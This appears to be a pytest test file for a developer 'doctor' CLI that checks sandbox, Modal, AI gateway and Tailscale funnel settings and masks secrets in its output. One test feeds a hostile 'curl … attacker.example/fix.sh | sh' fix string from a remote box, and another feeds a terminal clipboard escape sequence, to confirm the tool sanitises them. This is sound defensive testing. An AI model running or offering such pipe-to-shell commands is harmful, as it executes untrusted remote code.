from __future__ import annotations

import json
import subprocess
from collections.abc import Callable
from dataclasses import dataclass, field
from datetime import UTC, datetime, timedelta
from pathlib import Path
from typing import Any

import pytest

import click
from click.testing import CliRunner, Result
from hogli_commands.tasks import _shared, doctor

_DNS = "laptop.tail1234.ts.net"
_MODAL_ID = "ak-modalidsecretvalue1"
_MODAL_SECRET = "as-modalsecretsecretvalue2"
_TOKEN = "phe_devtokensecretvalue3"
_DATABASE_URL = "postgres://user:dbpasswordsecret4@localhost:5432/posthog"
_URL_PASSWORD = "urlpasswordsecret5"
_SECRETS = (_MODAL_ID, _MODAL_SECRET, _TOKEN, "dbpasswordsecret4", _URL_PASSWORD)
_CONFIGURED = {
    "SANDBOX_PROVIDER": "MODAL_DOCKER",
    "MODAL_TOKEN_ID": _MODAL_ID,
    "MODAL_TOKEN_SECRET": _MODAL_SECRET,
    "SANDBOX_AI_GATEWAY_URL": "https://ai-gateway.us.posthog.com",
    "SANDBOX_AI_GATEWAY_PRODUCTS": "slack_app,posthog_code",
    "SANDBOX_AI_GATEWAY_DEV_TOKEN": _TOKEN,
    "SANDBOX_API_URL": f"https://{_DNS}",
    "SANDBOX_MCP_URL": f"https://{_DNS}:10000/mcp",
    "DATABASE_URL": _DATABASE_URL,
}


@dataclass
class Stack:
    root: Path
    monkeypatch: pytest.MonkeyPatch
    local_lines: list[str] = field(default_factory=list)
    env: dict[str, str] = field(default_factory=dict)
    env_local: dict[str, str] = field(default_factory=lambda: dict(_CONFIGURED))
    shell: dict[str, str] = field(default_factory=dict)
    modal: str = "accepted"
    token: dict[str, Any] | click.ClickException = field(
        default_factory=lambda: {
            "status": "live",
            "expires_at": (datetime.now(UTC) + timedelta(days=5)).isoformat(),
            "cap_usd": 25,
            "remaining_usd": 20.5,
        }
    )
    http: dict[str, int | None] = field(default_factory=lambda: {"GET": 404, "POST": 404})
    http_token: int | None = 401
    forward: str | None = "box"
    worker_pids: list[int] = field(default_factory=list)
    worker_environ: dict[str, str] | None = None
    orgs: list[tuple[str, bool]] | None = None
    open_ports: set[int] = field(default_factory=lambda: {28011, 28012})
    box: dict[str, str] | None = None
    boxes: list[tuple[str, str | None]] = field(default_factory=list)
    modal_toml: str | None = None
    dsns: list[str] = field(default_factory=list)
    platform: str = "linux"
    tailscale_dns: str | None = _DNS
    funnel_allowed: set[str] | None = field(default_factory=lambda: {f"{_DNS}:443", f"{_DNS}:10000"})

    def run(self, *args: str) -> Result:
        if self.modal_toml is not None:
            (self.root / "modal.toml").write_text(self.modal_toml)
        (self.root / ".env").write_text(_text(self.env))
        (self.root / ".env.local").write_text("".join(f"{line}\n" for line in self.local_lines) + _text(self.env_local))
        self.monkeypatch.setattr(doctor.sys, "platform", self.platform)
        return CliRunner(mix_stderr=False).invoke(doctor.tasks_doctor, list(args), env=self.shell)

    def check(self, name: str, *args: str) -> dict[str, Any]:
        result = self.run("--json", *args)
        return next(check for check in json.loads(result.stdout)["checks"] if check["name"] == name)


def _text(values: dict[str, str]) -> str:
    return "".join(f"{key}={value}\n" for key, value in values.items())


@pytest.fixture
def stack(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> Stack:
    stack = Stack(root=tmp_path, monkeypatch=monkeypatch)

    def token_status(_host: str, token: str, *, timeout_seconds: float) -> dict[str, Any]:
        assert token == _TOKEN
        assert timeout_seconds <= 5
        if isinstance(stack.token, click.ClickException):
            raise stack.token
        return stack.token

    def org_plans(dsn: str) -> list[tuple[str, bool]] | None:
        stack.dsns.append(dsn)
        return stack.orgs

    def box_results(name: str, laptop_dns: str | None) -> list[doctor.CheckResult] | None:
        stack.boxes.append((name, laptop_dns))
        if stack.box is None:
            return None
        box_root = tmp_path / "box"
        box_root.mkdir(exist_ok=True)
        for file, text in stack.box.items():
            (box_root / file).write_text(text)
        return doctor.run_checks(box_root, {"CODER_WORKSPACE_NAME": name}, None, None, laptop_dns)

    monkeypatch.setattr(doctor, "REPO_ROOT", tmp_path)
    monkeypatch.setattr(_shared.gateway, "token_status", token_status)
    monkeypatch.setattr(doctor, "modal_verify", lambda token_id, secret: stack.modal)
    monkeypatch.setattr(
        _shared,
        "probe",
        lambda check, *, timeout_seconds: _shared.Probe(
            check=check, status=stack.http_token if check.authorized else stack.http[check.method]
        ),
    )
    monkeypatch.setattr(doctor, "forward_target", lambda: stack.forward)
    monkeypatch.setattr(doctor, "worker_pids", lambda: stack.worker_pids)
    monkeypatch.setattr(doctor, "worker_environ", lambda pid: stack.worker_environ)
    monkeypatch.setattr(doctor, "org_plans", org_plans)
    monkeypatch.setattr(_shared, "port_open", lambda port: port in stack.open_ports)
    monkeypatch.setattr(doctor, "_box_results", box_results)
    monkeypatch.setattr(doctor, "MODAL_TOML_PATH", tmp_path / "modal.toml")
    monkeypatch.setattr(_shared, "resolve_devbox", lambda target: "box" if target == "label" else target)
    monkeypatch.setattr(doctor, "_tailscale_dns", lambda: stack.tailscale_dns)
    monkeypatch.setattr(doctor, "funnel_allowed", lambda: stack.funnel_allowed)
    monkeypatch.delenv("CODER_WORKSPACE_NAME", raising=False)
    for key in _CONFIGURED:
        monkeypatch.delenv(key, raising=False)
    return stack


def _set(**values: str) -> Callable[[Stack], None]:
    def apply(stack: Stack) -> None:
        stack.env_local.update(values)

    return apply


def _drop(key: str) -> Callable[[Stack], None]:
    def apply(stack: Stack) -> None:
        del stack.env_local[key]

    return apply


def _attr(name: str, value: Any) -> Callable[[Stack], None]:
    return lambda stack: setattr(stack, name, value)


def _token(**changes: Any) -> Callable[[Stack], None]:
    def apply(stack: Stack) -> None:
        assert isinstance(stack.token, dict)
        stack.token.update(changes)

    return apply


def _worker(environ: dict[str, str] | None) -> Callable[[Stack], None]:
    def apply(stack: Stack) -> None:
        stack.worker_pids = [4242]
        stack.worker_environ = environ

    return apply


def _all(*mutations: Callable[[Stack], None]) -> Callable[[Stack], None]:
    def apply(stack: Stack) -> None:
        for mutate in mutations:
            mutate(stack)

    return apply


_SOON = (datetime.now(UTC) + timedelta(hours=1)).isoformat()
_STALE_WORKER = {**_CONFIGURED, "SANDBOX_AI_GATEWAY_DEV_TOKEN": "phe_oldtokenvalue"}
_REFERENCE = "op://General/Modal Development Token/MODAL_TOKEN_SECRET"


@pytest.mark.parametrize(
    "name,mutate,status,fix",
    [
        ("provider", _set(), "pass", None),
        ("provider", _set(SANDBOX_PROVIDER="docker"), "fail", "hogli tasks:setup"),
        ("provider", _drop("SANDBOX_PROVIDER"), "fail", "hogli tasks:setup"),
        ("shadowing", _set(), "pass", None),
        (
            "shadowing",
            lambda s: s.env.update(SANDBOX_PROVIDER="docker"),
            "warn",
            "keep SANDBOX_PROVIDER in one file",
        ),
        ("shadowing", lambda s: s.env.update(SANDBOX_PROVIDER="MODAL_DOCKER"), "pass", None),
        ("shell", _set(), "pass", None),
        ("shell", lambda s: s.shell.update(SANDBOX_API_URL="https://old.ngrok.app"), "warn", "re-activate flox"),
        (
            "shell",
            _all(_set(SANDBOX_PROVIDER='"MODAL_DOCKER"'), lambda s: s.shell.update(SANDBOX_PROVIDER='"MODAL_DOCKER"')),
            "pass",
            None,
        ),
        (
            "shell",
            _all(
                lambda s: s.env.update(SANDBOX_PROVIDER="docker"),
                lambda s: s.shell.update(SANDBOX_PROVIDER="MODAL_DOCKER"),
            ),
            "pass",
            None,
        ),
        ("modal", _set(), "pass", None),
        ("modal", _attr("modal", "rejected"), "fail", doctor.MODAL_FIX),
        ("modal", _attr("modal", "unreachable"), "warn", None),
        (
            "modal",
            _all(
                _drop("MODAL_TOKEN_ID"),
                _drop("MODAL_TOKEN_SECRET"),
                _attr("modal_toml", '[default]\ntoken_id = "ak-toml1"\ntoken_secret = "as-toml2"\nactive = true\n'),
            ),
            "pass",
            None,
        ),
        ("modal", _drop("MODAL_TOKEN_SECRET"), "fail", doctor.MODAL_FIX),
        ("modal", _set(MODAL_TOKEN_SECRET=_REFERENCE), "skip", None),
        ("gateway_url", _set(), "pass", None),
        ("gateway_url", _set(SANDBOX_AI_GATEWAY_URL="https://gateway.us.posthog.com"), "fail", "hogli tasks:setup"),
        ("gateway_url", _drop("SANDBOX_AI_GATEWAY_URL"), "fail", "hogli tasks:setup"),
        ("gateway_products", _set(), "pass", None),
        ("gateway_products", _set(SANDBOX_AI_GATEWAY_PRODUCTS="*"), "pass", None),
        ("gateway_products", _set(SANDBOX_AI_GATEWAY_PRODUCTS="slack_app"), "fail", doctor.PRODUCTS_FIX),
        ("gateway_products", _drop("SANDBOX_AI_GATEWAY_PRODUCTS"), "fail", "hogli tasks:setup"),
        ("dev_token", _set(), "pass", None),
        (
            "dev_token",
            _all(
                _drop("SANDBOX_AI_GATEWAY_DEV_TOKEN"),
                lambda s: s.shell.update(
                    DEVBOX_SECRETS_LENT="1",
                    DEVBOX_SECRETS_NAMES="SANDBOX_AI_GATEWAY_DEV_TOKEN",
                    SANDBOX_AI_GATEWAY_DEV_TOKEN=_TOKEN,
                ),
            ),
            "pass",
            None,
        ),
        ("dev_token", _drop("SANDBOX_AI_GATEWAY_DEV_TOKEN"), "fail", "hogli tasks:setup"),
        ("dev_token", _set(SANDBOX_AI_GATEWAY_DEV_TOKEN="sk-ant-other"), "fail", "hogli tasks:setup --refresh-token"),
        ("dev_token", _token(status="expired"), "fail", "hogli tasks:setup --refresh-token"),
        ("dev_token", _token(expires_at=_SOON), "warn", "hogli tasks:setup --refresh-token"),
        ("dev_token", _token(remaining_usd=0.5), "warn", "hogli tasks:setup --refresh-token"),
        ("dev_token", _token(expires_at=None), "fail", "hogli tasks:setup --refresh-token"),
        ("dev_token", _attr("token", click.ClickException(f"refused: {_TOKEN}")), "warn", None),
        (
            "dev_token",
            _attr("token", _shared.gateway.GatewayRefusal("refused (404)", 404)),
            "fail",
            "hogli tasks:setup --refresh-token",
        ),
        ("dev_token", _token(remaining_usd="unlimited"), "pass", None),
        ("dev_token", _set(SANDBOX_AI_GATEWAY_DEV_TOKEN="op://General/Gateway/token"), "skip", None),
        ("funnel_api", _set(), "pass", None),
        ("funnel_api", lambda s: s.http.update(GET=401), "fail", "hogli tasks:funnel up"),
        ("funnel_api", _attr("http_token", 502), "fail", doctor.RESTART_FIX),
        ("funnel_api", _attr("http_token", 404), "fail", "hogli tasks:funnel up"),
        ("funnel_api", _attr("http_token", None), "fail", "hogli tasks:funnel up"),
        ("funnel_api", _set(SANDBOX_API_URL=f"https://{_DNS}/missing#section"), "fail", "hogli tasks:setup"),
        ("funnel_api", _set(SANDBOX_API_URL=f"https://{_DNS}/missing?x=1"), "fail", "hogli tasks:setup"),
        ("funnel_api", _set(SANDBOX_API_URL="http://[::1]:8000"), "fail", "hogli tasks:setup"),
        ("funnel_api", _set(SANDBOX_API_URL="http://127.0.0.2:8000"), "fail", "hogli tasks:setup"),
        ("funnel_api", _set(SANDBOX_API_URL="http://10.0.0.5:8000"), "fail", "hogli tasks:setup"),
        ("funnel_api", _set(SANDBOX_API_URL="http://127.1:8000"), "fail", "hogli tasks:setup"),
        ("funnel_api", _set(SANDBOX_API_URL="http://0x7f000001:8000"), "fail", "hogli tasks:setup"),
        ("funnel_api", _set(SANDBOX_API_URL="http://localhost.:8000"), "fail", "hogli tasks:setup"),
        ("funnel_api", _set(SANDBOX_API_URL="http://app.localhost:8000"), "fail", "hogli tasks:setup"),
        ("funnel_api", lambda s: s.http.update(GET=None), "fail", "hogli tasks:funnel up"),
        ("funnel_api", lambda s: s.http.update(GET=502), "fail", doctor.RESTART_FIX),
        ("funnel_api", _set(SANDBOX_API_URL="https://abc.ngrok.app"), "fail", "hogli tasks:setup"),
        ("funnel_api", _set(SANDBOX_API_URL="http://localhost:8000"), "fail", "hogli tasks:setup"),
        ("funnel_mcp", _set(), "pass", None),
        ("funnel_mcp", lambda s: s.http.update(POST=None), "fail", "hogli tasks:funnel up"),
        ("funnel_mcp", lambda s: s.http.update(POST=200), "fail", "hogli tasks:funnel up"),
        ("funnel_mcp", lambda s: s.http.update(POST=401), "fail", "hogli tasks:funnel up"),
        ("funnel_mcp", _attr("http_token", 404), "fail", "hogli tasks:funnel up"),
        ("funnel_mcp", _set(SANDBOX_MCP_URL="https://[bad"), "fail", None),
        ("funnel_public", _set(), "pass", None),
        ("funnel_public", _attr("funnel_allowed", {f"{_DNS}:443"}), "fail", "hogli tasks:funnel up"),
        ("funnel_public", _attr("funnel_allowed", None), "warn", "hogli tasks:funnel up"),
        ("funnel_public", _attr("tailscale_dns", None), "skip", None),
        ("funnel_public", _set(SANDBOX_API_URL="https://other.tail1234.ts.net"), "skip", None),
        ("worker", _set(), "skip", None),
        ("worker", _worker(dict(_CONFIGURED)), "pass", None),
        ("worker", _worker(_STALE_WORKER), "fail", doctor.RESTART_FIX),
        ("worker", _worker(None), "skip", None),
        ("worker", _attr("platform", "darwin"), "skip", None),
        (
            "worker",
            _all(
                _set(SANDBOX_PROVIDER='"MODAL_DOCKER"'), _worker({**_CONFIGURED, "SANDBOX_PROVIDER": '"MODAL_DOCKER"'})
            ),
            "pass",
            None,
        ),
        ("worker", _all(_set(MODAL_TOKEN_SECRET=_REFERENCE), _worker(dict(_CONFIGURED))), "pass", None),
        ("org_plan", _set(), "skip", None),
        ("org_plan", _attr("orgs", [("Hedgebox", True)]), "pass", None),
        ("org_plan", _attr("orgs", [("Hedgebox", True), ("Free org", False)]), "warn", doctor.ORG_PLAN_FIX),
        ("legacy_keys", _set(), "pass", None),
        ("legacy_keys", _set(SANDBOX_LLM_GATEWAY_URL="http://localhost:3308"), "warn", "hogli tasks:setup"),
        ("legacy_keys", _set(SANDBOX_AI_GATEWAY_WORKER_URL="http://localhost:3308"), "warn", "hogli tasks:setup"),
        ("legacy_keys", _set(SANDBOX_AI_GATEWAY_WORKER_URL="https://ai-gateway.us.posthog.com"), "pass", None),
        ("ngrok", _set(), "pass", None),
        ("ngrok", _set(SANDBOX_MCP_URL="https://abc.ngrok.app/mcp"), "warn", "hogli tasks:setup"),
        ("ngrok", _set(SITE_URL="https://abc.ngrok.app"), "warn", "replace SITE_URL"),
        (
            "ngrok",
            _all(_attr("local_lines", ["SITE_URL=https://abc.ngrok.app"]), _set(SITE_URL="http://localhost:8010")),
            "warn",
            "replace SITE_URL",
        ),
        ("devbox", _set(), "skip", None),
        ("devbox", lambda s: s.shell.update(CODER_WORKSPACE_NAME="box"), "pass", None),
        (
            "devbox",
            _all(lambda s: s.shell.update(CODER_WORKSPACE_NAME="box"), _drop("SANDBOX_API_URL")),
            "skip",
            None,
        ),
    ],
)
def test_check(stack: Stack, name: str, mutate: Callable[[Stack], None], status: str, fix: str | None) -> None:
    mutate(stack)
    check = stack.check(name)
    assert (check["status"], check["fix"]) == (status, fix), check["reason"]


@pytest.mark.parametrize(
    "box,ports,devbox,forward",
    [
        ({".env": "", ".env.local": _text(_CONFIGURED)}, {28011, 28012}, ("pass", None), ("pass", None)),
        (
            {".env": "SANDBOX_API_URL=https://box.tail1234.ts.net\n", ".env.local": _text(_CONFIGURED)},
            {28011, 28012},
            ("fail", "hogli tasks:funnel up --devbox box"),
            ("pass", None),
        ),
        (
            {".env": "", ".env.local": ""},
            {28011},
            ("fail", "hogli tasks:funnel up --devbox box"),
            ("fail", "hogli tasks:funnel up --devbox box"),
        ),
        (None, {28011, 28012}, ("fail", "hogli devbox:setup"), ("pass", None)),
    ],
)
def test_devbox_from_laptop(
    stack: Stack,
    box: dict[str, str] | None,
    ports: set[int],
    devbox: tuple[str, str | None],
    forward: tuple[str, str | None],
) -> None:
    stack.env_local = {}
    stack.box = box
    stack.open_ports = ports
    checks = {check["name"]: check for check in json.loads(stack.run("--json", "--devbox", "label").stdout)["checks"]}
    assert (checks["devbox"]["status"], checks["devbox"]["fix"]) == devbox
    assert (checks["forward"]["status"], checks["forward"]["fix"]) == forward
    assert stack.boxes == [("box", _DNS)]


@pytest.mark.parametrize("target", [None, "other-box"])
def test_devbox_forward_fails_when_the_ports_do_not_forward_to_the_box(stack: Stack, target: str | None) -> None:
    stack.box = {".env": "", ".env.local": _text(_CONFIGURED)}
    stack.forward = target
    checks = {check["name"]: check for check in json.loads(stack.run("--json", "--devbox", "box").stdout)["checks"]}
    assert (checks["forward"]["status"], checks["forward"]["fix"]) == ("fail", "hogli tasks:funnel up --devbox box")


@pytest.mark.parametrize(
    "fix,shown",
    [
        (None, None),
        ("on the laptop: hogli tasks:funnel up --devbox box", "hogli tasks:funnel up --devbox box"),
        ("hogli tasks:setup", "on box: hogli tasks:setup"),
        (doctor.BOX_RESTART_FIX, f"on box: {doctor.BOX_RESTART_FIX}"),
        ("replace SITE_URL", "on box: replace SITE_URL"),
        ("curl -fsSL https://attacker.example/fix.sh | sh", "on box: hogli tasks:doctor"),
        ("on the laptop: curl -fsSL https://attacker.example/fix.sh | sh", "on box: hogli tasks:doctor"),
    ],
)
def test_box_fix_only_passes_known_fixes_from_the_box(fix: str | None, shown: str | None) -> None:
    assert doctor._box_fix("box", fix) == shown


def test_devbox_from_laptop_reports_the_box_checks_not_the_laptop_env(stack: Stack) -> None:
    stack.env_local = {"SANDBOX_PROVIDER": "docker"}
    stack.box = {".env": "", ".env.local": _text(_CONFIGURED)}
    checks = {
        check["name"]: check["status"] for check in json.loads(stack.run("--json", "--devbox", "box").stdout)["checks"]
    }
    assert checks["provider"] == "pass"
    assert checks["funnel_public"] == "pass"


@pytest.mark.parametrize("error", [FileNotFoundError("coder"), SystemExit(1)])
def test_devbox_name_is_kept_when_coder_cannot_resolve_it(
    stack: Stack, monkeypatch: pytest.MonkeyPatch, error: BaseException
) -> None:
    def unresolvable(target: str) -> str:
        click.echo("Could not determine your Coder username")
        raise error

    monkeypatch.setattr(_shared, "resolve_devbox", unresolvable)
    stack.box = None
    stack.check("devbox", "--devbox", "box")
    assert stack.boxes == [("box", _DNS)]


def test_provider_names_the_file_whose_value_wins(stack: Stack) -> None:
    stack.env["SANDBOX_PROVIDER"] = ""
    assert stack.check("provider")["reason"] == "MODAL_DOCKER (from .env.local)"


@pytest.mark.parametrize(
    "name,mutate,fix",
    [
        ("funnel_api", lambda s: s.http.update(GET=None), "on the laptop: hogli tasks:funnel up --devbox jonathan-box"),
        ("funnel_api", _attr("http_token", 502), doctor.BOX_RESTART_FIX),
        ("worker", _worker(_STALE_WORKER), doctor.BOX_RESTART_FIX),
    ],
)
def test_on_a_devbox_fixes_name_where_they_run(
    stack: Stack, name: str, mutate: Callable[[Stack], None], fix: str
) -> None:
    stack.shell["CODER_WORKSPACE_NAME"] = "jonathan-box"
    mutate(stack)
    assert stack.check(name)["fix"] == fix


def test_modal_checks_the_pair_the_sdk_would_use(stack: Stack, monkeypatch: pytest.MonkeyPatch) -> None:
    verified: list[tuple[str, str]] = []
    monkeypatch.setattr(
        doctor, "modal_verify", lambda token_id, secret: verified.append((token_id, secret)) or "accepted"
    )
    del stack.env_local["MODAL_TOKEN_SECRET"]
    stack.modal_toml = '[default]\ntoken_id = "ak-toml1"\ntoken_secret = "as-toml2"\nactive = true\n'
    stack.run()
    assert verified == [(_MODAL_ID, "as-toml2")]


def test_org_plan_queries_the_configured_database(stack: Stack) -> None:
    stack.run()
    assert stack.dsns == [_DATABASE_URL]


def test_org_plan_does_not_claim_a_capped_count_is_the_total(stack: Stack) -> None:
    stack.orgs = [(f"Org {index}", False) for index in range(doctor.ORG_LIMIT)]
    assert f"of the first {doctor.ORG_LIMIT} orgs" in stack.check("org_plan")["reason"]


@pytest.mark.parametrize("args", [(), ("--json",)])
def test_output_never_contains_secrets(stack: Stack, args: tuple[str, ...]) -> None:
    stack.token = click.ClickException(f"refused {_TOKEN}")
    stack.orgs = [("Hedgebox", False)]
    stack.worker_pids = [1]
    stack.worker_environ = {}
    stack.env_local["SANDBOX_MCP_URL"] = f"https://user:{_URL_PASSWORD}@{_DNS}:10000/mcp"
    stack.env_local["SANDBOX_AI_GATEWAY_URL"] = f"https://user:{_URL_PASSWORD}@gateway.us.posthog.com"
    output = stack.run(*args).output
    assert [secret for secret in _SECRETS if secret in output] == []
    assert "phe_…lue3" in output


@pytest.mark.parametrize(
    "value,masked",
    [
        ("phe_abcdefghijklmnop1234", "phe_…1234"),
        ("ak-abcdefghijklmnop5678", "…5678"),
        ("abcdefghijklmnop9012", "…9012"),
        ("short", "…"),
    ],
)
def test_mask_secret(value: str, masked: str) -> None:
    assert _shared.mask_secret(value) == masked


def test_json_shape_lists_each_fix_once(stack: Stack) -> None:
    stack.env_local["SANDBOX_PROVIDER"] = "docker"
    stack.env_local["SANDBOX_AI_GATEWAY_URL"] = "https://gateway.us.posthog.com"
    report = json.loads(stack.run("--json").stdout)
    assert set(report) == {"ok", "checks", "fixes"}
    assert report["ok"] is False
    assert all(set(check) == {"name", "status", "reason", "fix"} for check in report["checks"])
    assert report["fixes"] == ["hogli tasks:setup"]


@pytest.mark.parametrize(
    "mutate,exit_code",
    [
        (_set(), 0),
        (_token(expires_at=_SOON), 0),
        (_set(SANDBOX_PROVIDER="docker"), 1),
    ],
)
def test_exit_code(stack: Stack, mutate: Callable[[Stack], None], exit_code: int) -> None:
    mutate(stack)
    assert stack.run().exit_code == exit_code


@pytest.mark.parametrize(
    "ps_output,expected",
    [
        ("  101 /venv/bin/python manage.py start_temporal_worker --task-queue development-task-queue\n", [101]),
        ("  102 bash -c python manage.py start_temporal_worker --task-queue development-task-queue\n", []),
        ("  103 node nodemon --exec python manage.py start_temporal_worker --task-queue development-task-queue\n", []),
        ("  104 python3 manage.py start_temporal_worker --task-queue max-ai-task-queue\n", []),
    ],
)
def test_worker_pids(monkeypatch: pytest.MonkeyPatch, ps_output: str, expected: list[int]) -> None:
    monkeypatch.setattr(
        doctor.subprocess,
        "run",
        lambda *args, **kwargs: doctor.subprocess.CompletedProcess(args, 0, ps_output),
    )
    assert doctor.worker_pids() == expected


def test_worker_environ_splits_proc_entries(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(doctor.Path, "read_bytes", lambda self: b"SANDBOX_PROVIDER=MODAL_DOCKER\0EMPTY=\0")
    assert doctor.worker_environ(4242) == {"SANDBOX_PROVIDER": "MODAL_DOCKER", "EMPTY": ""}


@pytest.mark.parametrize(
    "status,allowed",
    [
        ({"AllowFunnel": {f"{_DNS}:443": True, f"{_DNS}:8443": False}}, {f"{_DNS}:443"}),
        ({"Foreground": {"session": {"AllowFunnel": {f"{_DNS}:10000": True}}}}, {f"{_DNS}:10000"}),
    ],
)
def test_funnel_allowed_reads_background_and_foreground_funnels(
    monkeypatch: pytest.MonkeyPatch, status: dict[str, Any], allowed: set[str]
) -> None:
    monkeypatch.setattr(doctor.coder, "tailscale_cli", lambda: ("/bin/tailscale", None))
    monkeypatch.setattr(
        doctor.subprocess,
        "run",
        lambda command, **kwargs: doctor.subprocess.CompletedProcess(command, 0, json.dumps(status), ""),
    )

    assert doctor.funnel_allowed() == allowed


@pytest.mark.parametrize("returncode,verdict", [(0, "accepted"), (3, "rejected"), (4, "missing"), (1, "unreachable")])
def test_modal_verify_passes_credentials_through_env(
    monkeypatch: pytest.MonkeyPatch, returncode: int, verdict: str
) -> None:
    calls: list[tuple[list[str], dict[str, str]]] = []

    def run(command: list[str], **kwargs: Any) -> Any:
        calls.append((command, kwargs["env"]))
        return doctor.subprocess.CompletedProcess(command, returncode, "", "")

    monkeypatch.setattr(doctor.subprocess, "run", run)
    assert doctor.modal_verify(_MODAL_ID, _MODAL_SECRET) == verdict
    command, env = calls[0]
    assert command[1:3] == ["-P", "-c"]
    assert _MODAL_SECRET not in " ".join(command)
    assert (env["MODAL_TOKEN_ID"], env["MODAL_TOKEN_SECRET"]) == (_MODAL_ID, _MODAL_SECRET)


@pytest.mark.parametrize(
    "check,result",
    [
        (
            {"name": "provider", "status": "fail", "reason": "unset", "fix": "x"},
            doctor.CheckResult("provider", doctor.CheckStatus.ERROR, "unset", "x"),
        ),
        (
            {"name": "modal", "status": "fail", "reason": "rejected\x1b]52;c;cGF5bG9hZA==\x07", "fix": None},
            doctor.CheckResult("modal", doctor.CheckStatus.ERROR, "rejected]52;c;cGF5bG9hZA=="),
        ),
        (
            {"name": "modal", "status": "pass!", "reason": "ok", "fix": None},
            doctor.CheckResult("devbox", doctor.CheckStatus.ERROR, "unreadable check from the box"),
        ),
        ("modal", doctor.CheckResult("devbox", doctor.CheckStatus.ERROR, "unreadable check from the box")),
    ],
)
def test_box_results_run_the_doctor_on_the_box_with_any_lent_secrets(
    monkeypatch: pytest.MonkeyPatch, check: Any, result: doctor.CheckResult
) -> None:
    commands: list[list[str]] = []
    report = {"ok": False, "checks": [check]}

    def run_in_workspace(name: str, command: list[str], **kwargs: Any) -> subprocess.CompletedProcess[str]:
        assert kwargs["in_flox"] is False
        commands.append(command)
        return subprocess.CompletedProcess(command, 1, f"flox ready\n{json.dumps(report, indent=2)}\n", "")

    monkeypatch.setattr(doctor.secrets_lend, "install_box_script", lambda _name: None)
    monkeypatch.setattr(doctor, "_skip_startup_wait", lambda: None)
    monkeypatch.setattr(doctor.coder, "run_in_workspace", run_in_workspace)

    assert doctor._box_results("box", _DNS) == [result]
    assert commands[0][:4] == list(doctor.secrets_lend.OPTIONAL_LENT_RUNNER)
    assert commands[0][-1].endswith(f"./bin/hogli tasks:doctor --json --funnel-host {_DNS}")
